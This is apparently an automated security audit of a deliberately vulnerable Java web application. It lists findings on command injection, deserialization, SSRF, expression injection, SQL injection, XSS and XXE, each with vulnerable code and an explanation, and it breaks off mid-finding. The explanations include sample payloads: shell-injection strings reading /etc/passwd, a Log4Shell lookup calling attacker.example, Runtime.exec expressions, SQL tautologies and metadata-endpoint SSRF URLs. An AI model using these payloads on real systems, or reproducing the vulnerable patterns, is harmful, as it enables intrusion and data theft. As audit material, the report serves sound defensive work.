
## src/main/java/org/joychou/RMI/Server.java



### [HIGH] Unauthenticated RMI Registry Enables Remote Deserialization
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502
- **Evidence**:
```
            Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
            LocateRegistry.createRegistry(1099);
            Registry registry = LocateRegistry.getRegistry();
            registry.bind("Hello", stub);
```
- **Explanation**: The application starts a Java RMI registry on the default port 1099 and binds a remote object without authentication or access control. The RMI registry accepts remote method invocations from any network client, and Java RMI deserializes method arguments from the JRMP stream. An attacker can connect to the registry and invoke registry methods such as `bind`/`rebind` with serialized payloads; if the classpath contains deserialization gadgets, this can lead to remote code execution. At minimum, it allows unauthorized lookup/binding and exposure of the exported remote service.

## src/main/java/org/joychou/controller/CommandInject.java



### [CRITICAL] OS Command Injection via User-Controlled filepath
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `filepath` request parameter is concatenated directly into a shell command string passed to `sh -c`. An attacker can supply a value such as `/tmp;cat /etc/passwd` or `/tmp%3Bcat /etc/passwd` to inject arbitrary shell commands. The command output is returned in the HTTP response, giving the attacker remote code execution and sensitive data disclosure on the server.

### [CRITICAL] OS Command Injection via Host Header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
        String host = request.getHeader("host");
        logger.info(host);
        String[] cmdList = new String[]{"sh", "-c", "curl " + host};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The attacker-controlled `Host` header is concatenated directly into a shell command executed by `sh -c`. By sending a crafted header such as `Host: example.com;cat /etc/passwd`, an attacker can inject arbitrary shell commands. The output is returned to the attacker, resulting in remote code execution. Even without shell metacharacters, using the header as a `curl` target can also cause server-side requests to attacker-controlled or internal hosts.

## src/main/java/org/joychou/controller/Cors.java



### [HIGH] CORS misconfiguration: reflected Origin with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The server reflects the attacker-controlled `Origin` header into `Access-Control-Allow-Origin` and enables `Access-Control-Allow-Credentials`. A malicious website can make credentialed requests from a victim’s browser and read the response, exposing the endpoint’s data (including personal information) to any origin.

### [MEDIUM] CORS wildcard allows cross-origin read of sensitive data
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```
        response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint returns personal data and sets `Access-Control-Allow-Origin: *`, allowing any website to fetch and read the response from a victim’s browser. This bypasses the same-origin policy for unauthenticated requests and exposes the endpoint’s data to arbitrary origins.

## src/main/java/org/joychou/controller/Deserialize.java



### [CRITICAL] Unsafe Java Deserialization of rememberMe Cookie
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```
        String rememberMe = cookie.getValue();
        byte[] decoded = Base64.getDecoder().decode(rememberMe);

        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The endpoint Base64-decodes an attacker-controlled cookie and passes it directly to `ObjectInputStream.readObject()`. Java deserialization can execute arbitrary code during object construction if a suitable gadget chain is present on the classpath (for example, Commons-Collections). An attacker can send a crafted serialized payload in the `rememberMe` cookie to achieve remote code execution on the server.

### [CRITICAL] Insecure Jackson Polymorphic Deserialization via User-Controlled Payload
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```
    @RequestMapping("/jackson")
    public void Jackson(String payload) {
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
            mapper.writeValueAsString(obj);
        } catch (IOException e) {
            e.printStackTrace();
        }
    }
```
- **Explanation**: The endpoint accepts a user-supplied `payload` request parameter and deserializes it with Jackson while `enableDefaultTyping()` is enabled. This enables polymorphic type handling, allowing an attacker to specify arbitrary class names in the JSON payload and instantiate dangerous gadget classes. Depending on available libraries and gadget chains, this can lead to remote code execution, JNDI/SSRF, or other server-side compromise.

### [MEDIUM] Insufficient Blacklist-Based Deserialization Filtering
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```
        try {
            AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
            in.readObject();
            in.close();
        } catch (InvalidClassException e) {
            logger.info(e.toString());
            return e.toString();
        }
```
- **Explanation**: This endpoint still deserializes attacker-controlled cookie data. The protection is described as a blacklist-based check via `AntObjectInputStream`. Blacklist-based deserialization filtering is generally insufficient because attackers may use unlisted gadget chains, alternative serialization paths, or classloader tricks. If any dangerous class or gadget is not blocked, an attacker can still achieve remote code execution.

## src/main/java/org/joychou/controller/Fastjson.java



### [CRITICAL] Unsafe Fastjson AutoType Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```
            JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The `/fastjson/deserialize` handler passes the raw request body directly to Fastjson’s `JSON.parseObject` without enabling safeMode or restricting deserializable types. Fastjson can process `@type` metadata and instantiate attacker-chosen classes; the same class contains a known `TemplatesImpl` gadget payload and uses `Feature.SupportNonPublicField`, demonstrating that private-field gadget chains are relevant. An attacker who can reach this endpoint can submit a malicious JSON body to trigger arbitrary code execution, potentially compromising the server.

## src/main/java/org/joychou/controller/FileUpload.java



## src/main/java/org/joychou/controller/Jwt.java



### [MEDIUM] Sensitive Cookie Without HttpOnly Flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40`
- **CWE**: CWE-1004
- **Evidence**:
```
        Cookie cookie = new Cookie(COOKIE_NAME, token);

        cookie.setMaxAge(86400);    // 1 DAY
        cookie.setPath("/");
        cookie.setSecure(true);
        response.addCookie(cookie);
```
- **Explanation**: The JWT authentication token is stored in the `USER_COOKIE` cookie without the `HttpOnly` attribute. If any XSS vulnerability exists in the application or a malicious browser extension is present, JavaScript can read `document.cookie`, steal the JWT, and use it to impersonate the victim for the lifetime of the token. The `Secure` flag only protects the cookie in transit over HTTPS; it does not prevent client-side script access.

## src/main/java/org/joychou/controller/Log4j.java



### [CRITICAL] Log4j2 JNDI injection (Log4Shell)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-74
- **Evidence**:
```
        logger.error(token);
```
- **Explanation**: An attacker can supply a crafted `token` such as `${jndi:ldap://attacker.example/exploit}` to the `/log4j` endpoint. The value is passed directly to `logger.error()`, which may trigger Log4j2 message lookup and JNDI resolution. If the application uses a vulnerable Log4j2 version with JNDI lookup enabled, the attacker can cause the server to connect to a malicious LDAP/RMI/DNS service and potentially load remote classes or deserialize attacker-controlled data, leading to remote code execution or data exfiltration.

## src/main/java/org/joychou/controller/PathTraversal.java



### [HIGH] Path Traversal Leading to Arbitrary File Read
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }

    private String getImgBase64(String imgFile) throws IOException {

        logger.info("Working directory: " + System.getProperty("user.dir"));
        logger.info("File path: " + imgFile);

        File f = new File(imgFile);
        if (f.exists() && !f.isDirectory()) {
            byte[] data = Files.readAllBytes(Paths.get(imgFile));
            return new String(Base64.encodeBase64(data));
        } else {
            return "File doesn't exist or is not a file.";
        }
    }
```
- **Explanation**: The `filepath` request parameter is passed directly to `new File()` and `Files.readAllBytes()` without validation or canonical path restriction. An attacker can supply sequences such as `../../../../../etc/passwd` to read arbitrary files accessible to the application process. Because the file contents are returned Base64-encoded, this allows direct disclosure of sensitive files such as configuration files, source code, private keys, or system files, leading to information disclosure and potentially further compromise.

## src/main/java/org/joychou/controller/QLExpress.java



### [CRITICAL] Expression Language Injection Leading Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:20`
- **CWE**: CWE-917
- **Evidence**:
```
    @RequestMapping("/vuln1")
    public String vuln1(HttpServletRequest req) throws Exception{
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
        System.out.println(r);
        return r.toString();
    }
```
- **Explanation**: The `/vuln1` endpoint accepts an arbitrary expression from the HTTP request body and passes it directly to `ExpressRunner.execute()` without validation or sandboxing. QLExpress expressions can instantiate Java classes and invoke methods, allowing an attacker to execute arbitrary Java code. The code comment itself demonstrates a remote class-loading payload using `java.net.URLClassLoader`, which can lead to full remote code execution, data exfiltration, file access, and lateral movement.

## src/main/java/org/joychou/controller/Rce.java



### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` HTTP request parameter is passed directly to `Runtime.exec()` without validation or sanitization. An attacker can supply arbitrary executable names and arguments, causing the server to execute OS commands with the privileges of the Java process. This can lead to remote code execution, data exfiltration, lateral movement, or full host compromise.

### [CRITICAL] OS Command Injection via ProcessBuilder Shell Execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:70`
- **CWE**: CWE-78
- **Evidence**:
```
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The `cmd` request parameter is passed directly to `/bin/sh -c`, allowing full shell command interpretation. An attacker can inject shell metacharacters, pipes, redirections, and chained commands. This provides direct remote code execution on the host running the application.

### [CRITICAL] Remote Code Execution via Script Engine Code Injection
- **File**: `src/main/java/org/joychou/controller/Rce.java:100`
- **CWE**: CWE-94
- **Evidence**:
```
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` parameter is interpolated into JavaScript source code and evaluated by the script engine. An attacker can supply a URL containing malicious JavaScript that calls Java APIs such as `java.lang.Runtime.getRuntime().exec(...)`, or break out of the `load("...")` string literal to inject JavaScript directly. This results in remote code execution with the privileges of the Java process.

### [HIGH] Server-Side Request Forgery via Script Engine URL Loading
- **File**: `src/main/java/org/joychou/controller/Rce.java:99`
- **CWE**: CWE-918
- **Evidence**:
```
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
```
- **Explanation**: The server fetches an arbitrary URL supplied by the attacker through the `jsurl` parameter. This allows the attacker to force the application to make outbound requests to internal services, cloud metadata endpoints, or restricted network resources. In combination with script execution, it can also be used to retrieve and execute attacker-controlled JavaScript.

### [CRITICAL] Unsafe SnakeYAML Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/Rce.java:113`
- **CWE**: CWE-502
- **Evidence**:
```
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
```
- **Explanation**: The `content` request parameter is parsed by SnakeYAML using the default unsafe constructor. Attacker-controlled YAML can instantiate arbitrary Java objects through YAML tags. This is a known deserialization gadget pattern that can lead to remote code execution, for example by loading remote classes or invoking dangerous constructors.

### [CRITICAL] Remote Code Execution via GroovyShell Evaluation
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
```
- **Explanation**: The `content` request parameter is passed directly to `GroovyShell.evaluate()`. Groovy code can call Java APIs, execute OS commands, read and write files, and access network resources. An attacker can submit malicious Groovy expressions such as `"open -a Calculator".execute()` or platform-specific command execution payloads to achieve remote code execution.

## src/main/java/org/joychou/controller/SQLI.java



### [CRITICAL] SQL Injection via JDBC Statement String Concatenation
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` request parameter is concatenated directly into a SQL query. An attacker can supply values such as `' or '1'='1` or use `UNION SELECT` payloads to bypass the intended `WHERE` condition and retrieve arbitrary rows, including all usernames and passwords. Because the query is executed with database credentials, this can lead to full database disclosure and, depending on database configuration, further compromise.

### [CRITICAL] SQL Injection via Misused PreparedStatement with Concatenated SQL
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);

logger.info(st.toString());
ResultSet rs = st.executeQuery();
```
- **Explanation**: Although `PreparedStatement` is used, the SQL string is built by concatenating user-controlled input before preparation. No `?` placeholder is used and no parameter is bound. An attacker can inject SQL syntax through `username`, for example `joychou' or 'a'='a`, to alter query semantics and extract sensitive data from the database.

### [HIGH] Sensitive Data Exposure of User Passwords
- **File**: `src/main/java/org/joychou/controller/SQLI.java:71`
- **CWE**: CWE-200
- **Evidence**:
```
String res_pwd = rs.getString("password");
String info = String.format("%s: %s\n", res_name, res_pwd);
result.append(info);
logger.info(info);
```
- **Explanation**: The endpoint reads the password field from the database, appends it to the HTTP response body, and also writes it to application logs. Any caller able to reach the endpoint can obtain user credentials, and credentials are persisted in logs where they may be exposed to log viewers, log aggregation systems, backups, or compromised infrastructure. The same pattern is repeated in `/sqli/jdbc/sec` and `/sqli/jdbc/ps/vuln`.

### [CRITICAL] SQL Injection via MyBatis Username Interpolation in vuln01
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
/**
 * <p>Sql injection of mybatis vuln code.</p>
 * <a href="http://localhost:8080/sqli/mybatis/vuln01?username=joychou' or '1'='1">http://localhost:8080/sqli/mybatis/vuln01?username=joychou' or '1'='1</a>
 * <p>select * from users where username = 'joychou' or '1'='1' </p>
 */
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The controller forwards the raw `username` parameter to a mapper method explicitly documented as vulnerable. The adjacent comment shows the resulting SQL as `select * from users where username = 'joychou' or '1'='1'`, indicating that the parameter is interpolated into the query rather than safely parameterized. An attacker can send a crafted `username` value to bypass the `WHERE` clause and retrieve all user records, including sensitive fields.

### [CRITICAL] SQL Injection via MyBatis LIKE Interpolation in vuln02
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
/**
 * <p>Sql injection of mybatis vuln code.</p>
 * <a href="http://localhost:8080/sqli/mybatis/vuln02?username=joychou' or '1'='1">http://localhost:8080/sqli/mybatis/vuln02?username=joychou' or '1'='1</a>
 * <p>select * from users where username like '%joychou' or '1'='1%' </p>
 */
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The `username` parameter is passed to a mapper method documented as vulnerable, with the example SQL showing the value interpolated into a `LIKE` clause: `select * from users where username like '%joychou' or '1'='1%'`. An attacker can inject SQL syntax through the `username` query parameter to modify the `LIKE` expression and extract arbitrary rows from the database.

### [CRITICAL] SQL Injection via MyBatis ORDER BY Interpolation in vuln03
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
/**
 * <p>Sql injection of mybatis vuln code.</p>
 * <a href="http://localhost:8080/sqli/mybatis/orderby/vuln03?sort=id desc--">http://localhost:8080/sqli/mybatis/orderby/vuln03?sort=id desc--</a>
 * <p> select * from users order by id desc-- asc</p>
 */
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is passed to a mapper method documented as vulnerable, with the example SQL showing it inserted directly into an `ORDER BY` clause: `select * from users order by id desc-- asc`. An attacker can inject SQL into the ordering clause, for example using `id desc--` to comment out the trailing `asc`, or use more advanced boolean, time-based, or subquery payloads to extract data or manipulate query behavior.

## src/main/java/org/joychou/controller/SSRF.java



### [CRITICAL] Server-Side Request Forgery and File Read via Unvalidated URL
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The `url` parameter is supplied by the user and passed directly to `HttpUtils.URLConnection(url)` without protocol, host, IP, or redirect validation. The endpoint comments indicate that protocols such as `file`, `ftp`, and `jar` are supported, so an attacker can request internal services, cloud metadata endpoints, or local files such as `file:///etc/passwd`, causing SSRF and arbitrary file disclosure.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in HttpURLConnection
- **File**: `src/main/java/org/joychou/controller/SSRF.java:88`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: The user-controlled `url` is passed directly to `HttpUtils.HttpURLConnection(url)` without any visible SSRF protection. An attacker can force the server to issue HTTP requests to internal network resources, for example `http://169.254.169.254/`, `http://127.0.0.1:8080/admin`, or other private endpoints, and receive the response content.

### [CRITICAL] Arbitrary File Read and SSRF via URL.openStream
- **File**: `src/main/java/org/joychou/controller/SSRF.java:127`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        InputStream inputStream = null;
        OutputStream outputStream = null;
        try {
            String downLoadImgFileName = WebUtils.getNameWithoutExtension(url) + "." + WebUtils.getFileExtension(url);
            // download
            response.setHeader("content-disposition", "attachment;fileName=" + downLoadImgFileName);

            URL u = new URL(url);
            int length;
            byte[] bytes = new byte[1024];
            inputStream = u.openStream(); // send request
            outputStream = response.getOutputStream();
            while ((length = inputStream.read(bytes)) > 0) {
                outputStream.write(bytes, 0, length);
            }

        } catch (Exception e) {
            logger.error(e.toString());
        } finally {
            if (inputStream != null) {
                inputStream.close();
            }
            if (outputStream != null) {
                outputStream.close();
            }
        }
    }
```
- **Explanation**: The endpoint creates a `URL` from user input and calls `u.openStream()` with no validation or SSRF hook. Java `URL` supports the `file:` protocol, so an attacker can read local files such as `file:///etc/passwd`. The response stream is copied directly to the HTTP response, resulting in arbitrary file disclosure. The same code also allows SSRF against internal HTTP services.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in Async HTTP Client
- **File**: `src/main/java/org/joychou/controller/SSRF.java:266`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: The `url` parameter is user-controlled and passed directly to `HttpUtils.HttpAsyncClients(url)`. No SSRF hook, protocol restriction, or IP allowlist is visible. An attacker can make the server request internal endpoints, scan ports, or access cloud metadata services through the async HTTP client.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in RestTemplate
- **File**: `src/main/java/org/joychou/controller/SSRF.java:278`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The `url` parameter is bound from the request and passed directly to `httpService.RequestHttpBanRedirects(url, headers)`. Even if redirects are disabled, the endpoint still allows direct SSRF against internal HTTP services because the target host, port, and path are attacker-controlled.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in RestTemplate
- **File**: `src/main/java/org/joychou/controller/SSRF.java:286`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: The user-controlled `url` is passed directly to `httpService.RequestHttp(url, headers)`. Without visible validation or SSRF protection, an attacker can force the application to request internal network resources, for example `http://localhost/admin`, private IP ranges, or cloud metadata endpoints.

### [HIGH] Server-Side Request Forgery via Unvalidated URL in Hutool HTTP Client
- **File**: `src/main/java/org/joychou/controller/SSRF.java:299`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The `url` parameter is taken directly from the request and passed to Hutool's `HttpUtil.get(url)`. No SSRF hook, protocol allowlist, or IP validation is performed. An attacker can use this endpoint to access internal HTTP services or sensitive metadata endpoints.

### [HIGH] SSRF via DNS Rebinding and Time-of-Check to Time-of-Use
- **File**: `src/main/java/org/joychou/controller/SSRF.java:310`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The URL is validated by `SecurityUtil.checkSSRFWithoutRedirect(url)` and then fetched separately by `HttpUtil.get(url)`. This is a time-of-check to time-of-use pattern. An attacker can control DNS records for the hostname so that the first resolution returns a safe public IP during validation, while a second resolution returns an internal IP such as `127.0.0.1` or `169.254.169.254` during the actual request. The global DNS cache property change also indicates reliance on DNS cache behavior rather than resolving and pinning the validated IP for the subsequent request.

## src/main/java/org/joychou/controller/SSTI.java



### [CRITICAL] Server-Side Template Injection (Velocity)
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: The HTTP request parameter `template` is passed directly to `Velocity.evaluate`, allowing an attacker to supply malicious Velocity template syntax. Velocity templates can invoke Java reflection APIs, enabling arbitrary code execution on the server, such as running OS commands via `java.lang.Runtime`.

## src/main/java/org/joychou/controller/SpEL.java



### [CRITICAL] Spring Expression Language (SpEL) Injection
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917
- **Evidence**:
```
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The `value` request parameter is passed directly to `SpelExpressionParser.parseExpression()` and evaluated. Because the default evaluation context permits type references and method invocation, an attacker can supply a malicious SpEL expression such as `T(java.lang.Runtime).getRuntime().exec("...")` to execute arbitrary operating system commands on the server, leading to remote code execution and full system compromise.

### [CRITICAL] Spring Expression Language (SpEL) Injection via Template Parser
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917
- **Evidence**:
```
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: User-controlled input is parsed as a SpEL template expression using `TemplateParserContext` and evaluated with an explicit `StandardEvaluationContext`. `StandardEvaluationContext` enables type references, constructors, and method invocation. An attacker can submit a payload such as `#{T(java.lang.Runtime).getRuntime().exec('...')}` to execute arbitrary commands, resulting in remote code execution.

## src/main/java/org/joychou/controller/URLRedirect.java



### [HIGH] Open Redirect via Spring MVC redirect prefix
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `url` request parameter is directly appended to Spring MVC's `redirect:` prefix and used as the target of the redirect without validation. An attacker can supply an arbitrary external URL, causing the application to redirect users to a malicious site. This can be used for phishing, credential theft, or bypassing URL validation checks that trust redirects from the application.

### [HIGH] Open Redirect via User-Controlled Location Header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
```
- **Explanation**: The `url` parameter is taken directly from the request and placed into the `Location` response header for a 301 redirect. Because the URL is not validated against a whitelist or internal path restriction, an attacker can force the browser to navigate to any external site. This enables phishing attacks, social engineering, and abuse of trusted application domains.

### [HIGH] Open Redirect via User-Controlled sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
```
- **Explanation**: The `url` request parameter is passed directly to `HttpServletResponse.sendRedirect()` without validation. An attacker can craft a link to this endpoint that redirects the victim to an arbitrary external URL. This can be exploited for phishing, token leakage through redirect chains, or bypassing security controls that assume redirects originate from trusted internal paths.

## src/main/java/org/joychou/controller/XSS.java



### [HIGH] Reflected Cross-Site Scripting
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `xss` request parameter is returned directly to the client without HTML encoding or output sanitization. An attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>`, and if the response is rendered as HTML, the injected script executes in the victim’s browser. This can lead to session theft, credential capture, or malicious actions performed as the victim.

### [HIGH] Stored Cross-Site Scripting via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:58`
- **CWE**: CWE-79
- **Evidence**:
```
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }

    /**
     * Vul Code.
     * StoredXSS Step2
     * http://localhost:8080/xss/stored/show
     *
     * @param xss unescape string
     */
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
- **Explanation**: The `/stored/store` endpoint stores attacker-controlled input directly into a cookie, and `/stored/show` later returns that cookie value directly to the browser without sanitization or encoding. An attacker can first submit a malicious payload such as `<script>alert(1)</script>` to `/xss/stored/store`, then cause a victim to visit `/xss/stored/show` with the poisoned cookie, resulting in execution of attacker-controlled JavaScript in the victim’s browser.

## src/main/java/org/joychou/controller/XStreamRce.java



### [CRITICAL] Unsafe XStream Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:27`
- **CWE**: CWE-502
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint parses attacker-controlled XML directly with XStream and explicitly enables `AnyTypePermission.ANY`, disabling type restrictions. An attacker can send a crafted XML payload to `/xstream` that deserializes arbitrary Java objects and triggers known gadget chains, resulting in remote code execution, sensitive data access, or full application compromise.

## src/main/java/org/joychou/controller/XXE.java



### [HIGH] XML External Entity (XXE) in XMLReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
            XMLReader xmlReader = XMLReaderFactory.createXMLReader();
            xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The endpoint parses attacker-controlled XML using a default `XMLReader` without disabling DOCTYPE declarations or external entity resolution. An attacker can send a malicious XML payload containing external entities (for example, `file://` or `http://` URIs) to read arbitrary local files, perform SSRF against internal services, or cause denial of service through entity expansion.

### [HIGH] XML External Entity (XXE) in SAXBuilder endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:94`
- **CWE**: CWE-611
- **Evidence**:
```
            SAXBuilder builder = new SAXBuilder();
            // org.jdom2.Document document
            builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: JDOM2 `SAXBuilder` is used to parse attacker-controlled XML without disabling DOCTYPE declarations or external general/parameter entities. An attacker can exploit this to resolve external entities, leading to arbitrary file disclosure, SSRF, or denial of service.

### [HIGH] XML External Entity (XXE) in SAXReader endpoint
- **File**: `src/main/java/org/joychou/controller/XXE.java:131`
